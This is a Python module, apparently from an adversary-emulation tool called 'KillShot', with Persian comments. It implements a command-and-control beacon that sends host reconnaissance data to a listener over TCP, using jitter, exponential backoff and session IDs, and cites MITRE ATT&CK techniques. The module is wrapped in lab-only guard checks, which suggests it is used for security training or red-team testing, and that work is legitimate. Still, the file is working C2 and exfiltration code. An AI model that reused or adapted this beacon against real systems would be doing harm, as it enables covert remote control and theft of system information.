"""
beacon.py — اتصال به C2 (T1071, T1571, T1008, T1105)

jitter + exponential backoff + session ID — شبیه‌سازی رفتار واقعی beacon.
"""
import json
import random
import socket
import time
import uuid
from . import guard, logger

log = logger.get_logger("beacon")


class BeaconSession:
    """یک session beacon — با session ID و retry logic."""

    def __init__(self, host: str, port: int, timeout: float = 3.0,
                 jitter: float = 0.3):
        self.host = guard.safe_host(host)
        self.port = port
        self.timeout = timeout
        self.jitter = jitter
        self.session_id = str(uuid.uuid4())[:8]
        self.attempts = 0

    def send_once(self, recon_data: dict) -> bool:
        """یک beacon می‌فرستد. True اگر موفق."""
        self.attempts += 1
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(self.timeout)
                s.connect((self.host, self.port))
                payload = json.dumps({
                    "type": "beacon",
                    "module": "KillShot",
                    "session_id": self.session_id,
                    "attempt": self.attempts,
                    "data": recon_data,
                }).encode("utf-8")
                s.sendall(payload)
            log.warning(
                f"Beacon ارسال شد → {self.host}:{self.port} "
                f"(session={self.session_id}, attempt={self.attempts})"
            )
            return True
        except (ConnectionRefusedError, socket.timeout, OSError) as e:
            log.info(f"C2 آماده نیست ({e.__class__.__name__})")
            return False

    def _jittered(self, base: float) -> float:
        """زمان با jitter — ۰.۷x تا ۱.۳x."""
        return base * (1.0 + random.uniform(-self.jitter, self.jitter))

    def loop(self, recon_data: dict, interval: int = 5,
             max_attempts: int = 3, backoff: float = 1.5) -> bool:
        """تلاش با jitter + exponential backoff."""
        wait = interval
        for attempt in range(1, max_attempts + 1):
            guard._check_stop()
            log.info(f"تلاش {attempt}/{max_attempts}...")
            if self.send_once(recon_data):
                return True
            if attempt < max_attempts:
                sleep_time = self._jittered(wait)
                log.info(f"صبر {sleep_time:.1f}s (backoff={backoff}x)...")
                time.sleep(sleep_time)
                wait *= backoff
        log.error("Beacon ناموفق بود — listener را روشن کن.")
        return False


def send_beacon(recon_data: dict, host: str, port: int,
                timeout: float = 3.0) -> bool:
    """یک beacon ساده (برای سازگاری)."""
    guard.assert_lab()
    session = BeaconSession(host=host, port=port, timeout=timeout)
    return session.send_once(recon_data)


def beacon_loop(recon_data: dict, host: str, port: int,
                interval: int = 5, max_attempts: int = 3) -> bool:
    """حلقه‌ی beacon با jitter + backoff."""
    guard.assert_lab()
    session = BeaconSession(host=host, port=port)
    return session.loop(recon_data, interval=interval,
                        max_attempts=max_attempts)


def run(cfg: dict, recon_data: dict | None = None) -> bool:
    if recon_data is None:
        from . import recon
        recon_data = recon.collect()

    return beacon_loop(
        recon_data,
        host=cfg.get("host", "127.0.0.1"),
        port=int(cfg.get("port", 4444)),
        interval=int(cfg.get("interval_sec", 5)),
        max_attempts=int(cfg.get("max_attempts", 3)),
    )